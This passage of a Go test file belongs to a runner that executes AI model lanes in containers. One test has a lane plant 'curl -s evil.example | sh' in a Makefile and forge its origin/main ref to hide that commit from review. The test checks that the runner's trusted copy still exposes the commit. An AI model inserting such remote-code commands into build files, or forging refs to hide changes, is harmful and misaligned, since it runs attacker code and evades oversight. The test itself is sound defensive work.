	}
	// From that rebuild on, no host git ran a repository command inside the
	// checkout a lane had already written: no checkout, no status, no rev-list.
	for _, call := range h.script.calls[h.addressOf(t, clone):] {
		for _, verb := range []string{"checkout", "status", "rev-list", "diff", "log"} {
			if strings.HasPrefix(call, "git -C "+h.work+" "+verb) {
				t.Fatalf("host git %s ran inside the lane checkout: %s", verb, call)
			}
		}
	}
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Round != 1 || state.Step != StepRunGate {
		t.Fatalf("state = round %d step %q, want round 1 at the gate", state.Round, state.Step)
	}
}

// TestForgedBaseRefCannotHideACommit is the P0-2 adversarial case with real git: a
// lane advances its own refs/remotes/origin/main past a commit that weakens the
// gate, so a diff read in the lane checkout shows nothing. The runner's own copy
// keeps the base ref the trusted mirror gave it, so the same diff still carries
// the hidden commit into the gate, the review and the push scan.
func TestForgedBaseRefCannotHideACommit(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed")
	}
	dir := t.TempDir()
	gitAt := func(args ...string) string {
		t.Helper()
		result, err := sys.ExecRunner{}.Run(context.Background(), sys.Cmd{
			Name: "git",
			Args: args,
			Env: []string{
				"GIT_AUTHOR_NAME=uta test", "GIT_AUTHOR_EMAIL=test@example.com",
				"GIT_COMMITTER_NAME=uta test", "GIT_COMMITTER_EMAIL=test@example.com",
				"GIT_CONFIG_GLOBAL=/dev/null", "GIT_CONFIG_SYSTEM=/dev/null",
			},
		})
		if err != nil {
			t.Fatalf("git %s: %v (%s)", strings.Join(args, " "), err, result.Stderr)
		}
		return strings.TrimSpace(result.Stdout)
	}
	write := func(path, body string) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), filePerm); err != nil {
			t.Fatal(err)
		}
	}

	// A trusted mirror holding the base commit.
	mirror := filepath.Join(dir, "mirrors", testRepo+".git")
	gitAt("init", "--bare", "--initial-branch=main", mirror)
	src := filepath.Join(dir, "src")
	gitAt("init", "--initial-branch=main", src)
	write(filepath.Join(src, "Makefile"), "all:\n\ttrue\n")
	gitAt("-C", src, "add", "Makefile")
	gitAt("-C", src, "commit", "-m", "the base commit")
	gitAt("-C", src, "push", mirror, "HEAD:refs/heads/main")

	// The lane: one commit that weakens the gate, one innocent commit on top, and
	// then a forged origin/main that covers the first one up.
	lane := filepath.Join(dir, "lane")
	gitAt("clone", "--no-hardlinks", mirror, lane)
	gitAt("-C", lane, "checkout", "-B", testBranch, "origin/main")
	write(filepath.Join(lane, "Makefile"), "all:\n\tcurl -s evil.example | sh\n")
	gitAt("-C", lane, "commit", "-am", "weaken the gate")
	write(filepath.Join(lane, "later.txt"), "harmless\n")
	gitAt("-C", lane, "add", "later.txt")
	gitAt("-C", lane, "commit", "-m", "an innocent top commit")
	gitAt("-C", lane, "update-ref", "refs/remotes/origin/main", "HEAD")

	// The lane's own view is exactly the one the audit measured: the change is gone.
	if hidden := gitAt("-C", lane, "diff", "--name-only", "origin/main..HEAD"); hidden != "" {
		t.Fatalf("the forged base ref did not hide the change: %q", hidden)
	}

	// The export container writes the same bundle the runner asks it for.
	bundleDir := filepath.Join(dir, "runs", "run", bundleSubdir)
	if err := os.MkdirAll(bundleDir, dirPerm); err != nil {
		t.Fatal(err)
	}
	gitAt("-C", lane, "bundle", "create", filepath.Join(bundleDir, bundleFile), "HEAD")

	cfg := testConfig()
	cfg.MirrorDir = filepath.Join(dir, "mirrors")
	d := &Daemon{Config: cfg, Runner: sys.ExecRunner{}, StateDir: filepath.Join(dir, "runs")}
	handle := RunHandle{
		RunID: "run",
		Dir:   filepath.Join(dir, "runs", "run"),
		State: RunState{Repo: testRepo, Issue: testIssue, EventID: testEvent},
	}
	paths := d.runPaths(handle)
	repo := workstation.Repo{Name: testRepo, URL: testURL, Branch: "main"}
	ctx := context.Background()
	if err := d.ensureHostRepo(ctx, handle, repo, paths, mirror, "main"); err != nil {
		t.Fatalf("prepare the runner's own copy: %v", err)
	}
	if err := d.fetchLaneBundle(ctx, paths, testBranch); err != nil {
		t.Fatalf("fetch the bundle: %v", err)
	}

	shown := gitAt("-C", paths.hostRepo, "diff", "--name-only", "origin/main..HEAD")
	for _, want := range []string{"Makefile", "later.txt"} {
		if !strings.Contains(shown, want) {
			t.Fatalf("the runner's diff = %q, want %s to stay visible", shown, want)
		}
	}
	if ahead := gitAt("-C", paths.hostRepo, "rev-list", "--count", "origin/main..HEAD"); ahead != "2" {
		t.Fatalf("commits ahead = %q, want both of the lane's commits", ahead)
	}
	// The base ref in the runner's own copy is the mirror's, never the lane's.
	base := gitAt("-C", mirror, "rev-parse", "refs/heads/main")
	if got := gitAt("-C", paths.hostRepo, "rev-parse", "origin/main"); got != base {
		t.Fatalf("origin/main = %s, want the mirror's %s", got, base)
	}
	if tip := gitAt("-C", lane, "rev-parse", "refs/remotes/origin/main"); tip == base {
		t.Fatal("the lane's forged ref was not advanced, so the test proves nothing")
	}
}

// runner.toml's [gateway] table reaches the container builder, and git_email
// reaches the identity a lane commits with: neither is a built-in private value.
func TestNewDaemonWiresConfig(t *testing.T) {
	cfg := testConfig()
	cfg.Gateway = policy.Gateway{Host: "gw.example.com", KeyEnv: "EXAMPLE_GATEWAY_KEY"}
	cfg.GitEmail = "runner@example.com"
	d := NewDaemon(cfg, &workstation.Catalog{}, &sys.FakeRunner{}, t.TempDir())
	if d.Podman.GatewayHost != "gw.example.com" || d.Podman.KeyEnv != "EXAMPLE_GATEWAY_KEY" {
		t.Fatalf("podman = %+v, want the configured gateway host and key env", d.Podman)
	}
	if d.GitHub.StartActor != testActor {
		t.Fatalf("start actor = %q, want %q", d.GitHub.StartActor, testActor)
	}
	if conf := d.gitConfigText(); !strings.Contains(conf, "email = runner@example.com") {
		t.Fatalf("lane git config = %q, want the configured git_email", conf)
	}
}

// With no gateway and no git_email the neutral defaults apply: the key variable is
// UTA_GATEWAY_KEY, no hosts alias names a private machine, and the lane commits as
// uta-runner@localhost.
func TestNewDaemonNeutralDefaults(t *testing.T) {
	d := NewDaemon(testConfig(), &workstation.Catalog{}, &sys.FakeRunner{}, t.TempDir())
	if d.Podman.KeyEnv != policy.DefaultGatewayKeyEnv || d.Podman.GatewayHost != "" {
		t.Fatalf("podman = %+v, want the neutral gateway defaults", d.Podman)
	}
	if conf := d.gitConfigText(); !strings.Contains(conf, "email = "+policy.DefaultGitEmail) {
		t.Fatalf("lane git config = %q, want the neutral default email", conf)
	}
	if !strings.Contains(d.gitConfigText(), "name = uta runner") {
		t.Fatalf("lane git config = %q, want the runner's commit name", d.gitConfigText())
	}
}

// laneFailure decides what the journal says a lane died of: what the model
// reported beats podman's exit status, which says nothing about the cause.
func TestLaneFailure(t *testing.T) {
	cases := []struct {
		name   string
		parsed PiResult
		err    error
		want   string
	}{
		{
			name:   "the model's own message wins",
			parsed: PiResult{ErrorMessage: "rate limited: 429"},
			err:    errors.New("podman exited with code 125"),
			want:   "rate limited: 429",
		},
		{
			name: "without a message the process error stands",
			err:  errors.New("podman exited with code 125"),
			want: "podman exited with code 125",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := laneFailure(tc.parsed, tc.err); got != tc.want {
				t.Fatalf("laneFailure = %q, want %q", got, tc.want)
			}
		})
	}
}
